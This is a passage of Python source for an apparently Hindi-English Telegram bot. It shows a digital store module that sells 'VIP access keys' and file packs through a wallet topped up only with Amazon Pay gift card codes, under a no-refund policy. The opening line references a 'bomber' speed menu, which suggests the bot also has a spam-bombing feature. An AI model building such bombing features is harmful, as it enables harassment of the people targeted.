            reply_markup=bomber_speed_kb(),
        )
        return True

    return False


# ============================================================
# STORE SECTION (VIP ALL IN ONE · Luxury Digital Shop)
# Keys + Files · Amazon Pay GC · No Refund
# ============================================================
STORE_DB_FILE = os.getenv("STORE_DB_FILE", "vip_store.db")
STORE_STOCK_DIR = os.getenv("STORE_STOCK_DIR", "store_stock_files")
os.makedirs(STORE_STOCK_DIR, exist_ok=True)


def _store_conn():
    import sqlite3
    conn = sqlite3.connect(STORE_DB_FILE, timeout=30)
    conn.row_factory = sqlite3.Row
    try:
        conn.execute("PRAGMA journal_mode=WAL;")
    except Exception:
        pass
    return conn


def store_init_db():
    conn = _store_conn()
    c = conn.cursor()
    c.execute("""CREATE TABLE IF NOT EXISTS store_users(
        telegram_id INTEGER PRIMARY KEY, username TEXT, first_name TEXT,
        balance REAL DEFAULT 0, total_orders INTEGER DEFAULT 0,
        created_at TEXT DEFAULT CURRENT_TIMESTAMP)""")
    c.execute("""CREATE TABLE IF NOT EXISTS store_products(
        id INTEGER PRIMARY KEY AUTOINCREMENT, name TEXT NOT NULL,
        group_name TEXT DEFAULT 'General', description TEXT DEFAULT '',
        status TEXT DEFAULT 'active', product_type TEXT DEFAULT 'key',
        created_at TEXT DEFAULT CURRENT_TIMESTAMP)""")
    c.execute("""CREATE TABLE IF NOT EXISTS store_plans(
        id INTEGER PRIMARY KEY AUTOINCREMENT, product_id INTEGER NOT NULL,
        plan_name TEXT NOT NULL, price REAL NOT NULL)""")
    c.execute("""CREATE TABLE IF NOT EXISTS store_orders(
        id INTEGER PRIMARY KEY AUTOINCREMENT, order_id TEXT UNIQUE,
        user_id INTEGER, product_id INTEGER, plan_id INTEGER,
        plan_name TEXT, price REAL, key_code TEXT, status TEXT DEFAULT 'completed',
        created_at TEXT DEFAULT CURRENT_TIMESTAMP)""")
    c.execute("""CREATE TABLE IF NOT EXISTS store_stock(
        id INTEGER PRIMARY KEY AUTOINCREMENT, product_id INTEGER, plan_id INTEGER,
        key_code TEXT NOT NULL, is_used INTEGER DEFAULT 0, used_by INTEGER,
        file_path TEXT DEFAULT '', file_name TEXT DEFAULT '')""")
    c.execute("""CREATE TABLE IF NOT EXISTS store_tx(
        id INTEGER PRIMARY KEY AUTOINCREMENT, user_id INTEGER, amount REAL,
        utr TEXT, status TEXT DEFAULT 'pending', created_at TEXT DEFAULT CURRENT_TIMESTAMP)""")
    # migrate columns if older DB
    try:
        cols = {r[1] for r in c.execute("PRAGMA table_info(store_stock)").fetchall()}
        if "file_path" not in cols:
            c.execute("ALTER TABLE store_stock ADD COLUMN file_path TEXT DEFAULT ''")
        if "file_name" not in cols:
            c.execute("ALTER TABLE store_stock ADD COLUMN file_name TEXT DEFAULT ''")
    except Exception:
        pass
    c.execute("SELECT COUNT(*) FROM store_products")
    if c.fetchone()[0] == 0:
        c.execute(
            "INSERT INTO store_products(name,group_name,description,product_type) VALUES(?,?,?,?)",
            ("VIP ACCESS KEY", "Keys", "Premium access key · instant delivery", "key"),
        )
        pid = c.lastrowid
        for n, pr in [("1 Day", 50), ("7 Days", 250), ("30 Days", 800)]:
            c.execute(
                "INSERT INTO store_plans(product_id,plan_name,price) VALUES(?,?,?)",
                (pid, n, pr),
            )
        c.execute(
            "INSERT INTO store_products(name,group_name,description,product_type) VALUES(?,?,?,?)",
            ("PREMIUM FILE PACK", "Files", "Digital file delivery · one unit per order", "file"),
        )
        fpid = c.lastrowid
        c.execute(
            "INSERT INTO store_plans(product_id,plan_name,price) VALUES(?,?,?)",
            (fpid, "Single File", 99),
        )
    conn.commit()
    conn.close()


try:
    store_init_db()
except Exception as _store_exc:
    logger.warning("store_init: %s", _store_exc)


def store_ensure_user(uid: int, username: str = "", first_name: str = ""):
    conn = _store_conn()
    conn.execute(
        "INSERT OR IGNORE INTO store_users(telegram_id,username,first_name) VALUES(?,?,?)",
        (uid, username or "", first_name or ""),
    )
    conn.commit()
    conn.close()


def store_get_user(uid: int):
    conn = _store_conn()
    r = conn.execute("SELECT * FROM store_users WHERE telegram_id=?", (uid,)).fetchone()
    conn.close()
    return dict(r) if r else None


def store_balance(uid: int) -> float:
    u = store_get_user(uid)
    return float(u["balance"]) if u else 0.0


def store_add_balance(uid: int, amount: float) -> float:
    """Credit wallet; returns new balance."""
    store_ensure_user(int(uid))
    conn = _store_conn()
    conn.execute(
        "UPDATE store_users SET balance = balance + ? WHERE telegram_id=?",
        (float(amount), int(uid)),
    )
    conn.commit()
    row = conn.execute(
        "SELECT balance FROM store_users WHERE telegram_id=?", (int(uid),)
    ).fetchone()
    conn.close()
    return float(row[0]) if row else 0.0


def store_products():
    conn = _store_conn()
    rows = conn.execute(
        "SELECT * FROM store_products WHERE status='active' ORDER BY id"
    ).fetchall()
    conn.close()
    return [dict(r) for r in rows]


def store_plans(pid: int):
    conn = _store_conn()
    rows = conn.execute(
        "SELECT * FROM store_plans WHERE product_id=? ORDER BY price", (pid,)
    ).fetchall()
    conn.close()
    return [dict(r) for r in rows]


def store_stock_count(plan_id: int) -> int:
    conn = _store_conn()
    n = conn.execute(
        "SELECT COUNT(*) FROM store_stock WHERE plan_id=? AND is_used=0", (plan_id,)
    ).fetchone()[0]
    conn.close()
    return int(n or 0)


STORE_NO_REFUND = (
    "┌─ POLICY ─────────────────┐\n"
    "│  NO REFUND · ALL FINAL   │\n"
    "│  GC / keys / files fixed │\n"
    "│  Wrong code = rejected   │\n"
    "└──────────────────────────┘"
)

STORE_AMAZON_PAY_NOTE = (
    "┌─ PAYMENT ────────────────┐\n"
    "│  AMAZON PAY GIFT CARD    │\n"
    "└──────────────────────────┘\n\n"
    "1) Buy Amazon Pay Gift Card = top-up amount\n"
    "2) Send <b>claim code</b> after amount\n"
    "3) Admin verifies → wallet credited\n\n"
    "Min <b>₹10</b> · Only Amazon Pay GC accepted"
)


def store_menu_kb(uid: int = 0):
    rows = [
        [styled_button("BROWSE COLLECTION", "store_browse", icon="star", style="primary")],
        [
            styled_button("WALLET", "store_wallet", icon="diamond", style="success"),
            styled_button("ORDERS", "store_orders", icon="chart", style="primary"),
        ],
        [styled_button("ADD BALANCE · AMAZON GC", "store_recharge", icon="zap", style="success")],
    ]
    if uid in ADMIN_IDS:
        rows.append([styled_button("STORE ADMIN", "store_admin", icon="crown", style="danger")])
    rows.append([styled_button("MAIN MENU", "main_home", icon="back")])
    return InlineKeyboardMarkup(rows)


def store_admin_kb():
    return InlineKeyboardMarkup(
        [
            [styled_button("PENDING GC TOPUPS", "store_pending_tx", icon="hourglass", style="primary")],
            [
                styled_button("ADD KEY PRODUCT", "store_add_product", icon="key", style="success"),
                styled_button("ADD FILE PRODUCT", "store_add_file_product", icon="folder", style="success"),
            ],
            [styled_button("ADD FILE STOCK", "store_add_file_stock", icon="rocket", style="primary")],
            [
                styled_button("LIST PRODUCTS", "store_admin_list", icon="search"),
                styled_button("REMOVE PRODUCT", "store_remove_product", icon="trash", style="danger"),
            ],
            [styled_button("BACK", "store_home", icon="back")],
        ]
    )


def _store_frame(title: str, subtitle: str = "") -> str:
    sub = f"\n   <i>{subtitle}</i>" if subtitle else ""
    return (
        f"┏━━━━━━━━━━━━━━━━━━━━━━━━┓\n"
        f"   <b>{title}</b>{sub}\n"
        f"┗━━━━━━━━━━━━━━━━━━━━━━━━┛"
    )


async def store_callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    q = update.callback_query
    await q.answer()
    uid = q.from_user.id if q.from_user else 0
    data = q.data or ""
    store_ensure_user(
        uid,
        q.from_user.username if q.from_user else "",
        q.from_user.first_name if q.from_user else "",
    )

    if data in ("mode_store", "store_home"):
        set_mode(uid, "store")
        bal = store_balance(uid)
        await _safe_edit_callback_message(
            q,
            f"{_store_frame('VIP LUXE STORE', 'keys · files · instant')}\n\n"
            f"◆ Wallet · <b>₹{bal:.2f}</b>\n"
            f"◆ Delivery · automatic\n"
            f"◆ Payment · Amazon Pay GC\n\n"
            f"{STORE_NO_REFUND}\n\n"
            f"<i>curated premium digital goods</i>",
            parse_mode="HTML",
            reply_markup=store_menu_kb(uid),
        )
        return

    if data == "store_wallet":
        bal = store_balance(uid)
        await _safe_edit_callback_message(
            q,
            f"{_store_frame('PRIVATE WALLET')}\n\n"
            f"◆ Balance · <b>₹{bal:.2f}</b>\n"
            f"◆ Currency · INR\n\n"
            f"{STORE_NO_REFUND}",
            parse_mode="HTML",
            reply_markup=store_menu_kb(uid),
        )
        return

    if data == "store_browse":
        prods = store_products()
        if not prods:
            await _safe_edit_callback_message(
                q,
                f"{_store_frame('COLLECTION')}\n\nEmpty shelf — check back soon.",
                parse_mode="HTML",
                reply_markup=store_menu_kb(uid),
            )
            return
        rows = []
        for p in prods:
            ptype = (p.get("product_type") or "key").lower()
            tag = "FILE" if ptype == "file" else "KEY"
            rows.append(
                [
                    InlineKeyboardButton(
                        f"◆ [{tag}] {p['name']}",
                        callback_data=f"store_prod:{p['id']}",
                    )
                ]
            )
        rows.append([styled_button("BACK", "store_home", icon="back")])
        await _safe_edit_callback_message(
            q,
            f"{_store_frame('COLLECTION', 'select a piece')}\n\n"
            f"{STORE_NO_REFUND}",
            parse_mode="HTML",
            reply_markup=InlineKeyboardMarkup(rows),
        )
        return

    if data.startswith("store_prod:"):
        pid = int(data.split(":")[1])
        conn = _store_conn()
        p = conn.execute("SELECT * FROM store_products WHERE id=?", (pid,)).fetchone()
        conn.close()
        if not p:
            await q.answer("Not found", show_alert=True)
            return
        p = dict(p)
        plans = store_plans(pid)
        ptype = (p.get("product_type") or "key").lower()
        rows = []
        for pl in plans:
            left = store_stock_count(pl["id"])
            rows.append(
                [
                    InlineKeyboardButton(
                        f"{pl['plan_name']} · ₹{float(pl['price']):.0f} · stock {left}",
                        callback_data=f"store_buy:{pid}:{pl['id']}",
                    )
                ]
            )
        rows.append([styled_button("BACK", "store_browse", icon="back")])
        desc = html_escape((p.get("description") or "").strip() or "Premium digital item")
        kind = "FILE DELIVERY" if ptype == "file" else "KEY DELIVERY"
        await _safe_edit_callback_message(
            q,
            f"{_store_frame(html_escape(p['name']), kind)}\n\n"
            f"{desc}\n\n"
            f"Select plan:\n\n{STORE_NO_REFUND}",
            parse_mode="HTML",
            reply_markup=InlineKeyboardMarkup(rows),
        )
        return

    if data.startswith("store_buy:"):
        parts = data.split(":")
        pid, plid = int(parts[1]), int(parts[2])
        conn = _store_conn()
        pl = conn.execute("SELECT * FROM store_plans WHERE id=?", (plid,)).fetchone()
        p = conn.execute("SELECT * FROM store_products WHERE id=?", (pid,)).fetchone()
        u = conn.execute(
            "SELECT * FROM store_users WHERE telegram_id=?", (uid,)
        ).fetchone()
        if not pl or not p or not u:
            conn.close()
            await q.answer("Missing data", show_alert=True)
            return
        pl, p, u = dict(pl), dict(p), dict(u)
        price = float(pl["price"])
        bal = float(u["balance"] or 0)
        ptype = (p.get("product_type") or "key").lower()
        if bal < price:
            conn.close()
            await _safe_edit_callback_message(
                q,
                f"{_store_frame('INSUFFICIENT')}\n\n"
                f"Need <b>₹{price:.0f}</b> · Wallet <b>₹{bal:.2f}</b>\n"
                f"Top up with Amazon Pay Gift Card.",
                parse_mode="HTML",
                reply_markup=store_menu_kb(uid),
            )
            return
        stock = conn.execute(
            "SELECT * FROM store_stock WHERE plan_id=? AND is_used=0 LIMIT 1", (plid,)
        ).fetchone()
        if not stock:
            conn.close()
            await _safe_edit_callback_message(
                q,
                f"{_store_frame('OUT OF STOCK')}\n\nRestock soon · contact support.",
                parse_mode="HTML",
                reply_markup=store_menu_kb(uid),
            )
            return
        stock = dict(stock)
        key_code = stock.get("key_code") or ""
        file_path = (stock.get("file_path") or "").strip()
        file_name = (stock.get("file_name") or "").strip() or os.path.basename(file_path)
        if ptype == "file" and (not file_path or not os.path.isfile(file_path)):
            conn.close()
            await _safe_edit_callback_message(
                q,
                f"{_store_frame('FILE MISSING')}\n\nStock file not on server. Admin restock.",
                parse_mode="HTML",
                reply_markup=store_menu_kb(uid),
            )
            return
        conn.execute(
            "UPDATE store_stock SET is_used=1, used_by=? WHERE id=?",
            (uid, stock["id"]),
        )
        conn.execute(
            "UPDATE store_users SET balance=balance-?, total_orders=total_orders+1 WHERE telegram_id=?",
            (price, uid),
        )
        oid = "ORD" + uuid.uuid4().hex[:10].upper()
        delivery_note = file_name if ptype == "file" else key_code
        conn.execute(
            "INSERT INTO store_orders(order_id,user_id,product_id,plan_id,plan_name,price,key_code,status) VALUES(?,?,?,?,?,?,?,?)",
            (oid, uid, pid, plid, pl["plan_name"], price, delivery_note, "completed"),
        )
        conn.commit()
        conn.close()

        if ptype == "file":
            body = (
                f"{_store_frame('ORDER COMPLETE', 'file delivered')}\n\n"
                f"Order · <code>{oid}</code>\n"
                f"Item · <b>{html_escape(p['name'])}</b>\n"
                f"Plan · {html_escape(pl['plan_name'])}\n"
                f"Paid · <b>₹{price:.0f}</b>\n"
                f"File · <code>{html_escape(file_name)}</code>\n\n"
                f"{STORE_NO_REFUND}"
            )
            await _safe_edit_callback_message(
                q, body, parse_mode="HTML", reply_markup=store_menu_kb(uid)
            )
            try:
                with open(file_path, "rb") as doc:
                    await context.bot.send_document(
                        chat_id=uid,
                        document=doc,
                        filename=file_name,
                        caption=f"◆ VIP STORE delivery · order <code>{oid}</code>",
                        parse_mode="HTML",
                    )
            except Exception as exc:
                logger.error("store file send: %s", exc)
                try:
                    await context.bot.send_message(
                        uid,
                        f"{pe('warn')} File send failed — contact admin with order <code>{oid}</code>",
                        parse_mode="HTML",
                    )
                except Exception:
                    pass
        else:
            await _safe_edit_callback_message(
                q,
                f"{_store_frame('ORDER COMPLETE', 'key delivered')}\n\n"
                f"Order · <code>{oid}</code>\n"
                f"Item · <b>{html_escape(p['name'])}</b>\n"
                f"Plan · {html_escape(pl['plan_name'])}\n"
                f"Paid · <b>₹{price:.0f}</b>\n\n"
                f"Key\n<code>{html_escape(key_code)}</code>\n\n"
                f"{STORE_NO_REFUND}",
                parse_mode="HTML",
                reply_markup=store_menu_kb(uid),
            )
        for admin in list(ADMIN_IDS):
            try:
                await context.bot.send_message(
                    admin,
                    f"◆ <b>STORE SALE</b>\nUser <code>{uid}</code>\n"
                    f"{html_escape(p['name'])} · ₹{price:.0f} · {ptype}\n"
                    f"Order <code>{oid}</code>",
                    parse_mode="HTML",
                )
            except Exception:
                pass
        return

    if data == "store_orders":
        conn = _store_conn()
        rows = conn.execute(
            "SELECT * FROM store_orders WHERE user_id=? ORDER BY id DESC LIMIT 15",
            (uid,),
        ).fetchall()
        conn.close()
        if not rows:
            text_out = f"{_store_frame('ORDERS')}\n\nNo purchases yet."
        else:
            lines = [f"{_store_frame('ORDERS')}\n"]
            for r in rows:
                r = dict(r)
                lines.append(
                    f"• <code>{r['order_id']}</code> · {html_escape(r.get('plan_name') or '')} · ₹{float(r['price']):.0f}"
                )
            text_out = "\n".join(lines)
        await _safe_edit_callback_message(
            q, text_out, parse_mode="HTML", reply_markup=store_menu_kb(uid)
        )
        return

    if data == "store_recharge":
        context.user_data["store_flow"] = "recharge_amount"
        await _safe_edit_callback_message(
            q,
            f"{_store_frame('ADD BALANCE')}\n\n"
            f"{STORE_AMAZON_PAY_NOTE}\n\n"
            f"{STORE_NO_REFUND}\n\n"
            f"Send amount first (min 10):\n<code>100</code>",
            parse_mode="HTML",
            reply_markup=InlineKeyboardMarkup(
                [[styled_button("CANCEL", "store_home", icon="cross")]]
            ),
        )
        return

    if data == "store_admin" and uid in ADMIN_IDS:
        context.user_data.pop("store_flow", None)
        context.user_data.pop("store_file_stock_pid", None)
        context.user_data.pop("store_file_stock_plid", None)
        conn = _store_conn()
        pc = conn.execute(
            "SELECT COUNT(*) FROM store_products WHERE status='active'"
        ).fetchone()[0]
        oc = conn.execute("SELECT COUNT(*) FROM store_orders").fetchone()[0]
        pending = conn.execute(
            "SELECT COUNT(*) FROM store_tx WHERE status='pending'"
        ).fetchone()[0]
        stock_left = conn.execute(
            "SELECT COUNT(*) FROM store_stock WHERE is_used=0"
        ).fetchone()[0]
        conn.close()
        await _safe_edit_callback_message(
            q,
            f"{_store_frame('STORE ADMIN', 'control room')}\n\n"
            f"◆ Active products · <b>{pc}</b>\n"
            f"◆ Orders · <b>{oc}</b>\n"
            f"◆ Free stock units · <b>{stock_left}</b>\n"
            f"◆ Pending GC · <b>{pending}</b>\n\n"
            f"Key stock:\n<code>stock PRODUCT_ID PLAN_ID\nkey1\nkey2</code>\n\n"
            f"File stock: use <b>ADD FILE STOCK</b> then upload file.",
            parse_mode="HTML",
            reply_markup=store_admin_kb(),
        )
        return

    if data == "store_admin_list" and uid in ADMIN_IDS:
        conn = _store_conn()
        prods = conn.execute(
            "SELECT * FROM store_products ORDER BY id DESC LIMIT 40"
        ).fetchall()
        conn.close()
        lines = [f"{_store_frame('CATALOG')}\n"]
        if not prods:
            lines.append("Empty.")
        for p in prods:
            p = dict(p)
            plans = store_plans(p["id"])
            ptype = p.get("product_type") or "key"
            plan_txt = ", ".join(
                f"{x['plan_name']}₹{float(x['price']):.0f}(#{x['id']})" for x in plans
            ) or "—"
            lines.append(
                f"#{p['id']} [{ptype}] <b>{html_escape(p['name'])}</b> · {p.get('status')}\n"
                f"   plans: {html_escape(plan_txt)}"
            )
        await _safe_edit_callback_message(
            q, "\n".join(lines), parse_mode="HTML", reply_markup=store_admin_kb()
        )
        return

    if data == "store_add_product" and uid in ADMIN_IDS:
        context.user_data["store_flow"] = "admin_add_product"
        context.user_data["store_new_ptype"] = "key"
        await _safe_edit_callback_message(
            q,
            f"{_store_frame('ADD KEY PRODUCT')}\n\n"
            f"<code>NAME | PLAN | PRICE | DESCRIPTION</code>\n\n"
            f"Example:\n<code>VIP KEY | 7 Days | 250 | Premium access</code>",
            parse_mode="HTML",
            reply_markup=InlineKeyboardMarkup(
                [[styled_button("CANCEL", "store_admin", icon="cross")]]
            ),
        )
        return

    if data == "store_add_file_product" and uid in ADMIN_IDS:
        context.user_data["store_flow"] = "admin_add_product"
        context.user_data["store_new_ptype"] = "file"
        await _safe_edit_callback_message(
            q,
            f"{_store_frame('ADD FILE PRODUCT')}\n\n"
            f"<code>NAME | PLAN | PRICE | DESCRIPTION</code>\n\n"
            f"Example:\n<code>Script Pack | Single | 199 | Ready .py tools</code>\n\n"
            f"Phir <b>ADD FILE STOCK</b> se files upload karo.",
            parse_mode="HTML",
            reply_markup=InlineKeyboardMarkup(
                [[styled_button("CANCEL", "store_admin", icon="cross")]]
            ),
        )
        return

    if data == "store_add_file_stock" and uid in ADMIN_IDS:
        conn = _store_conn()
        prods = conn.execute(
            "SELECT p.id as pid, p.name, pl.id as plid, pl.plan_name, pl.price "
            "FROM store_products p JOIN store_plans pl ON pl.product_id=p.id "
            "WHERE p.status='active' AND p.product_type='file' ORDER BY p.id, pl.id"
        ).fetchall()
        conn.close()
        if not prods:
            await _safe_edit_callback_message(
                q,
                f"{_store_frame('ADD FILE STOCK')}\n\n"
                f"Koi FILE product nahi. Pehle <b>ADD FILE PRODUCT</b> banao.",
                parse_mode="HTML",
                reply_markup=store_admin_kb(),
            )
            return
        rows = []
        for r in prods:
            r = dict(r)
            rows.append(
                [
                    InlineKeyboardButton(
                        f"◆ {r['name'][:18]} · {r['plan_name'][:12]} · ₹{float(r['price']):.0f}",
                        callback_data=f"store_fstock:{r['pid']}:{r['plid']}",
                    )
                ]
            )
        rows.append([styled_button("CANCEL", "store_admin", icon="cross")])
        await _safe_edit_callback_message(
            q,
            f"{_store_frame('ADD FILE STOCK', 'pick product')}\n\n"
            f"Button select karo → phir file upload.",
            parse_mode="HTML",
            reply_markup=InlineKeyboardMarkup(rows),
        )
        return

    if data.startswith("store_fstock:") and uid in ADMIN_IDS:
        parts = data.split(":")
        pid, plid = int(parts[1]), int(parts[2])
        context.user_data["store_file_stock_pid"] = pid
        context.user_data["store_file_stock_plid"] = plid
        context.user_data["store_flow"] = "admin_file_stock_upload"
        await _safe_edit_callback_message(
            q,
            f"{_store_frame('UPLOAD STOCK FILE')}\n\n"
            f"Product <code>{pid}</code> · Plan <code>{plid}</code>\n"
            f"Ab <b>document file</b> bhejo (pdf/zip/py/any).\n"
            f"Multiple files = multiple stock units.",
            parse_mode="HTML",
            reply_markup=InlineKeyboardMarkup(
                [[styled_button("DONE", "store_admin", icon="check")]]
            ),
        )
        return

    if data == "store_remove_product" and uid in ADMIN_IDS:
        context.user_data["store_flow"] = "admin_remove_product"
        conn = _store_conn()
        prods = conn.execute(
            "SELECT id,name,status,product_type FROM store_products WHERE status='active' ORDER BY id"
        ).fetchall()
        conn.close()
        lines = [f"{_store_frame('REMOVE PRODUCT')}\n\nProduct ID bhejo:\n"]
        for p in prods:
            p = dict(p)
            lines.append(
                f"#{p['id']} [{p.get('product_type')}] — {html_escape(p['name'])}"
            )
        if not prods:
            lines.append("No active products.")
        await _safe_edit_callback_message(
            q,
            "\n".join(lines),
            parse_mode="HTML",
            reply_markup=InlineKeyboardMarkup(
                [[styled_button("CANCEL", "store_admin", icon="cross")]]
            ),
        )
        return

    if data == "store_pending_tx" and uid in ADMIN_IDS:
        conn = _store_conn()
        txs = conn.execute(
            "SELECT * FROM store_tx WHERE status='pending' ORDER BY id DESC LIMIT 20"
        ).fetchall()
        conn.close()
        if not txs:
            await _safe_edit_callback_message(
                q,
                f"{_store_frame('PENDING GC')}\n\nQueue clear.",
                parse_mode="HTML",
                reply_markup=store_admin_kb(),
            )
            return
        lines = [f"{_store_frame('PENDING AMAZON GC')}\n"]
        rows = []
        for t in txs:
            t = dict(t)
            lines.append(
                f"#{t['id']} · user <code>{t['user_id']}</code> · ₹{float(t['amount']):.0f}\n"
                f"GC <code>{html_escape(t.get('utr') or '')}</code>"
            )
            rows.append(
                [
                    styled_button(f"OK #{t['id']}", f"store_tx_ok:{t['id']}", icon="check"),
                    styled_button(f"NO #{t['id']}", f"store_tx_no:{t['id']}", icon="cross"),
                ]
            )
        rows.append([styled_button("BACK", "store_admin", icon="back")])
        await _safe_edit_callback_message(
            q, "\n".join(lines), parse_mode="HTML", reply_markup=InlineKeyboardMarkup(rows)
        )
        return

    if data.startswith("store_tx_ok:") and uid in ADMIN_IDS:
        tid = int(data.split(":")[1])
        conn = _store_conn()
        t = conn.execute(
            "SELECT * FROM store_tx WHERE id=? AND status='pending'", (tid,)
        ).fetchone()
        if t:
            t = dict(t)
            conn.execute("UPDATE store_tx SET status='approved' WHERE id=?", (tid,))
            conn.execute(
                "UPDATE store_users SET balance=balance+? WHERE telegram_id=?",
                (float(t["amount"]), t["user_id"]),
            )
            conn.commit()
            try:
                await context.bot.send_message(
                    t["user_id"],
                    f"{_store_frame('TOPUP APPROVED')}\n\n"
                    f"Amazon GC · <b>₹{float(t['amount']):.0f}</b> credited.\n\n"
                    f"{STORE_NO_REFUND}",
                    parse_mode="HTML",
                )
            except Exception:
                pass
        conn.close()
        await q.answer("Approved")
        await _safe_edit_callback_message(
            q,
            f"✓ TX #{tid} approved.",
            parse_mode="HTML",
            reply_markup=store_admin_kb(),
        )
        return

    if data.startswith("store_tx_no:") and uid in ADMIN_IDS:
        tid = int(data.split(":")[1])
        conn = _store_conn()
        t = conn.execute(
            "SELECT * FROM store_tx WHERE id=? AND status='pending'", (tid,)
        ).fetchone()
        conn.execute("UPDATE store_tx SET status='rejected' WHERE id=?", (tid,))
        conn.commit()
        if t:
            t = dict(t)
            try:
                await context.bot.send_message(
                    t["user_id"],
                    f"{_store_frame('TOPUP REJECTED')}\n\n"
                    f"Request #{tid} declined.\n\n{STORE_NO_REFUND}",
                    parse_mode="HTML",
                )
            except Exception:
                pass
        conn.close()
        await q.answer("Rejected")
        await _safe_edit_callback_message(
            q,
            f"✕ TX #{tid} rejected.",
            parse_mode="HTML",
            reply_markup=store_admin_kb(),
        )
        return


async def handle_store_text(update: Update, context: ContextTypes.DEFAULT_TYPE) -> bool:
    flow = context.user_data.get("store_flow")
    msg = update.message
    if not msg or not msg.text:
        return False
    uid = msg.from_user.id if msg.from_user else 0
    text = msg.text.strip()
    store_ensure_user(uid)

    if flow == "admin_add_product":
        context.user_data.pop("store_flow", None)
        ptype = context.user_data.pop("store_new_ptype", "key") or "key"
        if uid not in ADMIN_IDS:
            return True
        parts = [x.strip() for x in text.split("|")]
        if len(parts) < 3:
            await msg.reply_text(
                "Format: <code>NAME | PLAN | PRICE | DESCRIPTION</code>",
                parse_mode="HTML",
                reply_markup=store_admin_kb(),
            )
            return True
        name, plan_name, price_s = parts[0], parts[1], parts[2]
        desc = parts[3] if len(parts) > 3 else ""
        try:
            price = float(re.sub(r"[^\d.]", "", price_s) or "0")
        except ValueError:
            price = 0
        if not name or price <= 0:
            await msg.reply_text("Invalid name/price.", reply_markup=store_admin_kb())
            return True
        conn = _store_conn()
        cur = conn.execute(
            "INSERT INTO store_products(name,group_name,description,product_type,status) VALUES(?,?,?,?,?)",
            (name[:80], "Files" if ptype == "file" else "Keys", desc[:200], ptype, "active"),
        )
        pid = cur.lastrowid
        conn.execute(
            "INSERT INTO store_plans(product_id,plan_name,price) VALUES(?,?,?)",
            (pid, plan_name[:40], price),
        )
        plid = conn.execute("SELECT last_insert_rowid()").fetchone()[0]
        conn.commit()
        conn.close()
        extra = (
            f"\nAb <b>ADD FILE STOCK</b> → <code>{pid} {plid}</code> → file upload"
            if ptype == "file"
            else f"\nStock:\n<code>stock {pid} {plid}\nKEY1</code>"
        )
        await msg.reply_text(
            f"{_store_frame('PRODUCT CREATED')}\n\n"
            f"ID <code>{pid}</code> · Plan <code>{plid}</code>\n"
            f"<b>{html_escape(name)}</b> [{ptype}]\n"
            f"{html_escape(plan_name)} · ₹{price:.0f}{extra}",
            parse_mode="HTML",
            reply_markup=store_admin_kb(),
        )
        return True

    if flow == "admin_file_stock_meta":
        if uid not in ADMIN_IDS:
            context.user_data.pop("store_flow", None)
            return True
        parts = text.split()
        try:
            pid, plid = int(parts[0]), int(parts[1])
        except Exception:
            await msg.reply_text(
                "Format: <code>PRODUCT_ID PLAN_ID</code>",
                parse_mode="HTML",
                reply_markup=store_admin_kb(),
            )
            return True
        context.user_data["store_file_stock_pid"] = pid
        context.user_data["store_file_stock_plid"] = plid
        context.user_data["store_flow"] = "admin_file_stock_upload"
        await msg.reply_text(
            f"{_store_frame('UPLOAD STOCK FILE')}\n\n"
            f"Product <code>{pid}</code> · Plan <code>{plid}</code>\n"
            f"Ab <b>file document</b> bhejo (pdf/zip/py/any).",
            parse_mode="HTML",
            reply_markup=InlineKeyboardMarkup(
                [[styled_button("CANCEL", "store_admin", icon="cross")]]
            ),
        )
        return True

    if flow == "admin_remove_product":
        context.user_data.pop("store_flow", None)
        if uid not in ADMIN_IDS:
            return True
        try:
            pid = int(re.sub(r"\D", "", text) or "0")
        except ValueError:
            pid = 0
        if pid <= 0:
            await msg.reply_text("Invalid ID.", reply_markup=store_admin_kb())
            return True
        conn = _store_conn()
        row = conn.execute(
            "SELECT name FROM store_products WHERE id=?", (pid,)
        ).fetchone()
        if not row:
            conn.close()
            await msg.reply_text("Not found.", reply_markup=store_admin_kb())
            return True
        conn.execute(
            "UPDATE store_products SET status='inactive' WHERE id=?", (pid,)
        )
        conn.commit()
        conn.close()
        await msg.reply_text(
            f"✓ Product #{pid} ({html_escape(row[0])}) deactivated.",
            parse_mode="HTML",
            reply_markup=store_admin_kb(),
        )
        return True

    if flow == "recharge_amount":
        try:
            amt = float(re.sub(r"[^\d.]", "", text) or "0")
        except ValueError:
            amt = 0
        if amt < 10:
            await msg.reply_text("Min ₹10.", parse_mode="HTML")
            return True
        context.user_data["store_recharge_amt"] = amt
        context.user_data["store_flow"] = "recharge_gc"
        await msg.reply_text(
            f"{_store_frame('GIFT CARD CODE')}\n\n"
            f"Amount <b>₹{amt:.0f}</b>\n\n"
            f"{STORE_AMAZON_PAY_NOTE}\n\n"
            f"Amazon Pay GC claim code bhejo.\n\n{STORE_NO_REFUND}",
            parse_mode="HTML",
            reply_markup=InlineKeyboardMarkup(
                [[styled_button("CANCEL", "store_home", icon="cross")]]
            ),
        )
        return True

    if flow in ("recharge_utr", "recharge_gc"):
        amt = float(context.user_data.get("store_recharge_amt") or 0)
        context.user_data.pop("store_flow", None)
        context.user_data.pop("store_recharge_amt", None)
        gc_code = text[:120].strip()
        conn = _store_conn()
        cur = conn.execute(
            "INSERT INTO store_tx(user_id,amount,utr,status) VALUES(?,?,?,?)",
            (uid, amt, gc_code, "pending"),
        )
        tid = cur.lastrowid
        conn.commit()
        conn.close()
        await msg.reply_text(
            f"{_store_frame('TOPUP QUEUED')}\n\n"
            f"Request <b>#{tid}</b>\n"
            f"Amazon GC · ₹{amt:.0f}\n"
            f"Admin verify pending.\n\n{STORE_NO_REFUND}",
            parse_mode="HTML",
            reply_markup=store_menu_kb(uid),
        )
        for admin in list(ADMIN_IDS):
            try:
                await context.bot.send_message(
                    admin,
                    f"◆ <b>AMAZON GC TOPUP</b>\n#{tid} user <code>{uid}</code>\n"
                    f"₹{amt:.0f}\nGC <code>{html_escape(gc_code)}</code>",
                    parse_mode="HTML",
                )
            except Exception:
                pass
        return True

    if uid in ADMIN_IDS and text.lower().startswith("stock "):
        lines = text.split("\n")
        parts = lines[0].split()
        if len(parts) >= 3:
            try:
                pid, plid = int(parts[1]), int(parts[2])
                keys = [ln.strip() for ln in lines[1:] if ln.strip()]
                conn = _store_conn()
                n = 0
                for k in keys:
                    conn.execute(
                        "INSERT INTO store_stock(product_id,plan_id,key_code,is_used,file_path,file_name) VALUES(?,?,?,0,'','')",
                        (pid, plid, k),
                    )
                    n += 1
                conn.commit()
                conn.close()
                await msg.reply_text(
                    f"✓ Added {n} key units · product {pid} plan {plid}.",
                    parse_mode="HTML",
                )
                return True
            except Exception as e:
                await msg.reply_text(f"Error: {e}")
                return True
    return False


